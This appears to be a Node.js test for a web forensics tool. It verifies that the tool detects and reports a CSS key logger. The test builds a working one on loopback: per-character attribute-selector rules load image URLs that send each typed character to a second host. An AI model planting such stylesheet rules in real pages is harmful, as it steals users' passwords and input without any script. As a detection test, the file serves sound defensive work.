'use strict';
require('./safe-port'); // a random port Chromium refuses (net::ERR_UNSAFE_PORT) is asked again
// A CSS key logger: the page mirrors a field's value into its value attribute (as some frameworks do), and a stylesheet from another
// origin has one rule per character, input[value$="a"] { background-image: url(<other>/k?c=a) }. The browser loads the image for the
// last character typed; no script sends anything, and a character typed again loads nothing new. Recorded twice: a password field
// (matched live, in memory) and an ordinary text field (matched from the journal). Each finding covers every key typed, says how many
// were typed again with no request of their own, never says "the whole text", names the stylesheet Chromium reports as the requester,
// and holds no typed character. Two address forms: the character in the query (url(/k?c=a)) and in the last part of the path
// (url(/k/a.gif)), where the finding's address withholds that part. The cases verify. Loopback only (127.0.0.1 and 127.0.0.2).
const assert = require('node:assert'); const { verifyCase } = require('../lib/case-verifier');
const http = require('http'); const { spawn } = require('child_process'); const fs = require('fs'); const path = require('path'); const zlib = require('zlib');
const NL = String.fromCharCode(10); const TYPED = 'Fwr.Test.q7k2@example.invalid';
const CHARS = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789.@-_';
const distinct = new Set(TYPED).size; const repeats = TYPED.length - distinct;
const root = path.join(__dirname, '..'); const bin = path.join(root, 'node_modules', 'electron', 'dist', process.platform === 'win32' ? 'electron.exe' : process.platform === 'darwin' ? 'Electron.app/Contents/MacOS/Electron' : 'electron');
function record(kind, form) {
  return new Promise((resolve, reject) => {
    const hits = [];
    const sink = http.createServer((q, s) => {
      if (q.url.startsWith('/kl.css')) { s.setHeader('content-type', 'text/css'); return s.end(CHARS.split('').map((c) => 'input[value$="' + c + '"] { background-image: url("http://' + q.headers.host + (form === 'path' ? '/k/' + encodeURIComponent(c) + '.gif' : '/k?c=' + encodeURIComponent(c)) + '"); }').join(NL)); }
      if (q.url.startsWith('/k?') || q.url.startsWith('/k/')) { hits.push(q.url); s.setHeader('content-type', 'image/gif'); return s.end(Buffer.from('R0lGODlhAQABAAAAACw=', 'base64')); }
      s.end('');
    });
    sink.listen(0, '127.0.0.2', () => {
      const X = 'http://127.0.0.2:' + sink.address().port;
      const field = kind === 'password' ? '<input type="password" id="f" name="pw" autocomplete="current-password">' : '<input type="text" id="f" name="note" autocomplete="off">';
      const PAGE = '<!doctype html><html><head><link rel="stylesheet" href="' + X + '/kl.css"></head><body><form>' + field + '</form><script>document.getElementById("f").addEventListener("input", function (e) { e.target.setAttribute("value", e.target.value); });</script></body></html>';
      const srv = http.createServer((q, s) => { if (q.url === '/') { s.setHeader('content-type', 'text/html'); return s.end(PAGE); } s.end(''); });
      srv.listen(0, '127.0.0.1', () => {
        const env = { ...process.env, FWR_LURE: JSON.stringify({ id: 'css-keylog-' + kind + '-' + form, url: 'http://127.0.0.1:' + srv.address().port + '/' }), FWR_LURE_NO_CLICK: '1', FWR_LURE_AFTER_TYPE_MS: '4000', FWR_LURE_TYPE: TYPED, FWR_LURE_TYPE_FIELD: kind };
        const child = spawn(bin, [path.join(root, 'tools', 'live-lure-run.js')], { env, cwd: root }); let log = ''; child.stdout.on('data', (d) => { log += d; }); child.stderr.on('data', (d) => { log += d; });
        child.on('exit', (code) => { srv.close(); sink.close(); const m = log.match(/"case_id":"(CASE-[^"]+)"/); if (code !== 0 || !m) return reject(new Error(kind + ': exit ' + code + ' ' + log.slice(-1500))); resolve({ dir: path.join(root, 'test-artifacts', 'live-cases', m[1]), id: m[1], hits }); });
      });
    });
  });
}
(async () => {
  const dirs = []; try {
    const M = require('../lib/case-model'); const out = {};
    for (const [kind, form] of [['password', 'query'], ['password', 'path'], ['text', 'path']]) {
      const r = await record(kind, form); dirs.push(r.dir); const label = kind + ' (' + form + ')';
      assert.equal(r.hits.length, distinct, kind + ': the stylesheet loaded one image per distinct character');
      const lines = zlib.gunzipSync(fs.readFileSync(path.join(r.dir, 'events.ndjson.gz'))).toString().split(NL).filter(Boolean); const ev = lines.map(JSON.parse);
      const reqs = ev.filter((e) => e.type === 'network-request' && /[/]k([?]c=|[/][^/]+[.]gif$)/.test(e.url || '')); assert.equal(reqs.length, distinct, kind + ': each image request is journaled'); assert.ok(reqs.every((e) => e.initiator && e.initiator.type === 'parser' && /[/]kl[.]css$/.test(e.initiator.url)), kind + ': Chromium reports the stylesheet as the initiator');
      const model = M.buildCaseModel({ manifest: { case_id: r.id }, events: ev, artifacts: [] }); const obs = M.deriveObservations(model, ev);
      if (kind === 'password') {
        const f = ev.filter((e) => e.type === 'typed-secret-sent' && /^one character per request/.test(e.encoding)); const top = f.reduce((a, b) => (b.matched_chars > (a ? a.matched_chars : -1) ? b : a), null);
        assert.ok(top && top.matched_chars === TYPED.length && top.repeats_not_sent === repeats && top.whole_value === false, 'password: every key, ' + repeats + ' typed again: ' + JSON.stringify(f.map((e) => [e.matched_chars, e.repeats_not_sent, e.whole_value, e.reported_at_finish])));
        assert.ok(top.initiator && /[/]kl[.]css$/.test(top.initiator.url), 'password: the stylesheet is named');
        if (form === 'path') { assert.equal(top.where, 'in the last part of the address path'); assert.ok(/^http:[/][/]127[.]0[.]0[.]2:[0-9]+[/]k[/]/.test(top.url) && top.url.endsWith('/k/[withheld]'), 'the path part that carried the character is withheld: ' + top.url); }
        for (const l of lines.filter((x) => x.includes('"typed-secret-sent"'))) assert.ok(!l.includes('q7k2') && !l.includes('Fwr.T'), 'password: no finding holds the typed text');
        const o = obs.find((x) => x.id === 'typed-secret-sent-while-typing'); assert.ok(o && /up to 29 of 29 characters/.test(o.detail) && /typed again with no request of their own/.test(o.detail) && /stylesheet at http:[/][/]127[.]0[.]0[.]2:[0-9]+[/]kl[.]css/.test(o.detail) && !/the whole text/.test(o.detail), 'password observation: ' + (o && o.detail));
        out['password_' + form] = { matched: top.matched_chars, repeats: top.repeats_not_sent };
      } else {
        const k = M.deriveCaptureChannels(model, ev).keys_one_by_one[0]; assert.ok(k && k.keys === TYPED.length && k.repeats === repeats, 'text: every key, ' + repeats + ' typed again: ' + JSON.stringify(k));
        const o = obs.find((x) => x.id === 'keystrokes-sent-one-by-one'); assert.ok(o && new RegExp('Of 29 consecutive keys [(]of 29 typed[)], ' + distinct + ' were each carried alone').test(o.detail) && /made by the document or stylesheet at/.test(o.detail), 'text observation: ' + (o && o.detail));
        if (form === 'path') assert.deepEqual(k.where, ['in the last part of the address path']);
        out['text_' + form] = { keys: k.keys, repeats: k.repeats };
      }
      const v = await verifyCase(r.dir); assert.equal(v.valid, true, label + ': the case verifies');
    }
    console.log(JSON.stringify({ ok: true, test: 'a CSS key logger (stylesheet rules, one image per character)', distinct, repeats, ...out }));
  } catch (e) { console.error(e); process.exitCode = 1; } finally { if (!process.env.FWR_KEEP_LIVE_CASE) for (const d of dirs) for (const p of [d, d + '.webcase.zip', d + '.webcase.zip.sha256']) fs.rmSync(p, { recursive: true, force: true }); }
})();
